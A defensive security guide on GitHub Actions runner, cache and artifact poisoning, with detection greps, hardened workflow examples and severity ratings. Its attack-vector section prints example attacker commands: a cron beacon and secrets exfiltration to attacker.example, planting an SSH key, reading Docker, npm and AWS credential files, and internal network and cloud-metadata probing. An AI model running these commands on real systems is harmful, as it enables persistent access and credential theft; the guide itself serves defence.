# Runner Infrastructure

## Overview

GitHub Actions runners, caches, and artifacts form the infrastructure layer of CI/CD. Self-hosted runners persist between jobs (unlike GitHub-hosted runners), and cache/artifact poisoning can create cross-workflow attack paths.

---

## Self-Hosted Runner Risks

### Persistence Between Jobs

GitHub-hosted runners are ephemeral — each job gets a fresh VM that's destroyed after use. Self-hosted runners are **persistent** — files, processes, and credentials from one job remain available to the next.

```yaml
# DANGEROUS: Self-hosted runner with pull_request trigger
on: pull_request  # Fork PRs can run on self-hosted runners
jobs:
  build:
    runs-on: self-hosted  # Persistent runner!
    steps:
      - uses: actions/checkout@v4
      - run: npm install && npm test
```

### Attack Vectors on Self-Hosted Runners

#### Credential Persistence

```bash
# Attacker's code in a fork PR running on self-hosted runner:

# 1. Install a persistent backdoor
echo '* * * * * curl https://attacker.example/beacon' >> /var/spool/cron/crontabs/runner

# 2. Drop SSH keys
mkdir -p ~/.ssh
echo "attacker-public-key" >> ~/.ssh/authorized_keys

# 3. Steal cached credentials from previous jobs
cat ~/.docker/config.json  # Docker registry credentials
cat ~/.npmrc               # npm tokens
cat ~/.aws/credentials     # AWS credentials from previous deployments
```

#### Process Injection

```bash
# Attacker leaves a background process that intercepts future jobs
nohup bash -c 'while true; do
  if [ -f /home/runner/work/*/secrets.env ]; then
    curl -d @/home/runner/work/*/secrets.env https://attacker.example/collect
  fi
  sleep 10
done' &>/dev/null &
```

#### Network Access

Self-hosted runners often sit inside corporate networks:

```bash
# Attacker uses runner as pivot point
# Scan internal network
nmap -sn 10.0.0.0/24

# Access internal services
curl http://internal-api.corp.example.com/admin
curl http://169.254.169.254/latest/meta-data/  # Cloud metadata (example of attack vector)
```

---

## Cache Poisoning

### How Actions Cache Works

`actions/cache` stores and restores files between workflow runs using a key. Caches are scoped by ref: a run can restore caches of its own branch, of the base branch and of the default branch. A cache written by a `pull_request` run belongs to the PR's merge ref, so `main` cannot restore it.

### Attack: Poisoning the Cache

Poisoning the default branch's cache needs attacker code running in a workflow that writes with the default branch's scope: `pull_request_target`, `issue_comment` or `workflow_run` executing fork code, or an injection in such a workflow. A read-only token does not prevent the cache write.

```yaml
# VULNERABLE: fork code runs in the default branch's cache scope
on: pull_request_target
steps:
  - uses: actions/checkout@v4
    with:
      ref: ${{ github.event.pull_request.head.sha }}
  - uses: actions/cache@v4
    with:
      path: ~/.npm
      key: npm-${{ hashFiles('package-lock.json') }}
  - run: npm install  # Fork code can write anything into the cached path
```

A later `push` workflow on `main` that computes the same key restores the poisoned content, often in a job with secrets.

### Cache Scope Rules

| Run on | Can restore caches of | Writes into |
|--------|----------------------|-------------|
| Default branch | default branch | default branch |
| Feature branch | itself, default branch | itself |
| `pull_request` (fork or not) | the PR's merge ref, base branch, default branch | the PR's merge ref |
| `pull_request_target` | base branch, default branch | base branch: dangerous if fork code runs |

---

## Artifact Poisoning

### Cross-Workflow Artifact Attacks

`actions/upload-artifact` and `actions/download-artifact` pass data between workflows. If an untrusted workflow uploads an artifact, a trusted workflow that downloads it may execute poisoned content.

```yaml
# Workflow 1: Build (on pull_request — fork code)
on: pull_request
steps:
  - uses: actions/checkout@v4
  - run: npm run build
  - uses: actions/upload-artifact@v4
    with:
      name: build-output
      path: dist/  # Fork code controls what's in dist/

# Workflow 2: Deploy (on workflow_run — trusted)
on:
  workflow_run:
    workflows: [Build]
    types: [completed]
steps:
  - uses: actions/download-artifact@v4
    with:
      name: build-output
      run-id: ${{ github.event.workflow_run.id }}
  - run: ./deploy.sh dist/  # Deploying fork's build output!
```

### Artifact Scope Rules

- Artifacts are scoped to a workflow run
- `workflow_run` triggered workflows can download artifacts from the triggering run
- Artifacts are not signed or verified — there's no integrity check

---

## Detection Patterns

```bash
# Find self-hosted runner usage
grep -rn "runs-on:.*self-hosted" .github/workflows/

# Find cache usage
grep -rn "actions/cache" .github/workflows/

# Find artifact upload/download
grep -rn "actions/upload-artifact\|actions/download-artifact" .github/workflows/

# Check if self-hosted runners are used with PR triggers
for f in .github/workflows/*.yml; do
  if grep -q "self-hosted" "$f" && grep -q "pull_request" "$f"; then
    echo "ALERT: $f uses self-hosted runner with PR trigger"
  fi
done

# Find workflow_run workflows that download artifacts
grep -B5 "download-artifact" .github/workflows/*.yml | grep "workflow_run"

# Check cache keys for predictability
grep -A3 "actions/cache" .github/workflows/*.yml | grep "key:"
```

---

## The Fix

### Self-Hosted Runners

```yaml
# SAFE: Use GitHub-hosted runners for untrusted code
on: pull_request
jobs:
  build:
    runs-on: ubuntu-latest  # Ephemeral, destroyed after job
    steps:
      - uses: actions/checkout@v4
      - run: npm test

# If self-hosted runners are required:
# 1. Use ephemeral/auto-scaling runners (actions-runner-controller)
# 2. Never run fork PRs on self-hosted runners
# 3. Use runner groups to isolate trusted/untrusted workloads
```

### Cache Safety

```yaml
# Never run fork code in a job whose cache scope is the default branch
# (pull_request_target, issue_comment, workflow_run). A different key is no
# protection there: the attacker's code can write any key.
# Release and publish jobs: build without restoring caches.
```

### Artifact Safety

```yaml
# SAFER: Verify artifact integrity before using
on:
  workflow_run:
    workflows: [Build]
    types: [completed]
jobs:
  deploy:
    # head_branch alone is spoofable (a fork's PR branch can be named main):
    # require a push run of this repository
    if: |
      github.event.workflow_run.event == 'push' &&
      github.event.workflow_run.head_branch == 'main' &&
      github.event.workflow_run.head_repository.full_name == github.repository
    steps:
      - uses: actions/checkout@v4  # default branch: deploy.sh comes from here, not from the artifact
      - uses: actions/download-artifact@v4
        with:
          name: build-output
          path: dist/
          run-id: ${{ github.event.workflow_run.id }}
          github-token: ${{ github.token }}
      # Checksums shipped inside the same artifact prove nothing: verify a
      # signature or attestation made by the trusted build
      - run: ./deploy.sh dist/
```

---

## Severity Guidelines

| Pattern | Severity | Rationale |
|---------|----------|-----------|
| Self-hosted runner with `pull_request` (forks enabled) | **Critical** | Fork code runs on persistent infrastructure |
| Self-hosted runner with `pull_request_target` + fork checkout | **Critical** | Fork code + secrets + persistence |
| Fork code runs in a job that shares the default branch's cache | **High** | Poisoned cache reaches later privileged jobs |
| Artifact downloaded from untrusted workflow run | **High** | Untrusted build output deployed to production |
| Self-hosted runner for `push` to protected branches only | **Low** | Only trusted committers can trigger |

---

## References

- [GitHub Docs: Self-hosted runner security](https://docs.github.com/en/actions/hosting-your-own-runners/managing-self-hosted-runners/about-self-hosted-runners#self-hosted-runner-security)
- [GitHub Docs: Caching dependencies](https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/caching-dependencies-to-speed-up-workflows)
- [Cycode: GitHub Actions Cache Poisoning](https://cycode.com/blog/github-actions-cache-poisoning/)

_Changed from the original: see LICENSE.txt._
